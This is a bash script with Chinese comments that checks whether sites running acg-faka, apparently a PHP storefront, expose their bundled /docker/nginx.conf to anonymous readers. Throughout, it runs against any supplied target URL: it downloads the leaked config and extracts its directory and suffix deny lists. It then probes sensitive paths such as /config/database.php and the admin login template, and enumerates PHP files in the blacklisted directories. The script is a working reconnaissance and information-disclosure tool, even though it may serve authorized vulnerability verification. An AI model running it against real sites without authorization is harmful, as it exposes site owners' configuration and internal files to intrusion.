#!/usr/bin/env bash
# acg-faka webroot 遗留 /docker/nginx.conf 匿名可读 验证脚本
# 用法: bash acg_faka_docker_nginx_conf_expose.sh https://TARGET
# 全程零凭据，仅低频 GET。

set -u
T="${1:-https://TARGET}"

echo "=== [1] 判断 /docker/ 是否真实目录（区分 nginx 403 与应用软 404） ==="
hdr=$(curl -sk -D- -o /dev/null "$T/docker/" 2>&1)
echo "$hdr" | head -8
code=$(printf '%s' "$hdr" | awk 'NR==1{print $2}')
len=$(printf '%s' "$hdr" | grep -i '^content-length:' | tr -d '\r' | awk '{print $2}')
if [ "$code" = "403" ]; then
  echo "[+] /docker/ = 403 (len=${len:-?}) → 真实目录，继续"
elif [ "$code" = "200" ] && [ "${len:-0}" -gt 10000 ]; then
  echo "[-] 200 且正文 ~13.5KB，疑似应用软 404「页面没有找到」，路径大概率不存在"
else
  echo "[?] code=$code len=${len:-?}，人工判断"
fi

echo
echo "=== [2] 下载 /docker/nginx.conf ==="
curl -sk -D- "$T/docker/nginx.conf" -o ./nginx.conf.leak
echo "--- 落盘大小: $(wc -c < ./nginx.conf.leak 2>/dev/null || echo 0) 字节"
echo "--- 首行: $(head -1 ./nginx.conf.leak 2>/dev/null)"
grep -q 'acg-faka' ./nginx.conf.leak 2>/dev/null && echo "[+] 命中 acg-faka 官方镜像 nginx 配置" || echo "[?] 首行未含 acg-faka，人工复核"

echo
echo "=== [3] 解析配置中的「应封死」清单 ==="
echo "--- 目录黑名单:"
grep -oE '\^/\(([^)]+)\)' ./nginx.conf.leak 2>/dev/null | tr -d '^/(|)' | tr '|' ' '
echo "--- 后缀黑名单:"
grep -oE '\\\.\([^)]*\)\$' ./nginx.conf.leak 2>/dev/null | head -2
echo "--- 单入口规则:"
grep -nE 'index\\\.php|return 404' ./nginx.conf.leak 2>/dev/null | head -5

echo
echo "=== [4] 验证加固是否真的没生效（核心判据） ==="
probe() {
  local p="$1"
  local out
  out=$(curl -sk -o /dev/null -w '%{http_code} %{size_download} %{content_type}' "$T$p")
  echo "  $p -> $out"
}
probe "/config/database.php"
probe "/app/View/Admin/Authentication/Login.html"
probe "/app/Plugin/Entrance/Config/Info.php"
echo "  期望: 前两项 404（配置要求）; 实际 200 即证明该 nginx 配置未启用"
echo "  200 + text/html + 0 字节 = PHP 已执行且输出为空（最典型）"

echo
echo "=== [5] 照单枚举目录黑名单（只在 [4] 证明未生效时才跑） ==="
for d in config kernel runtime vendor encryption tests docker; do
  for f in index.php database.php config.php app.php; do
    c=$(curl -sk -o /dev/null -w '%{http_code}' "$T/$d/$f")
    [ "$c" = "200" ] && echo "  [HIT] /$d/$f"
  done
done

echo
echo "=== done. 证据请保留响应头 (curl -D) 与原始 body ==="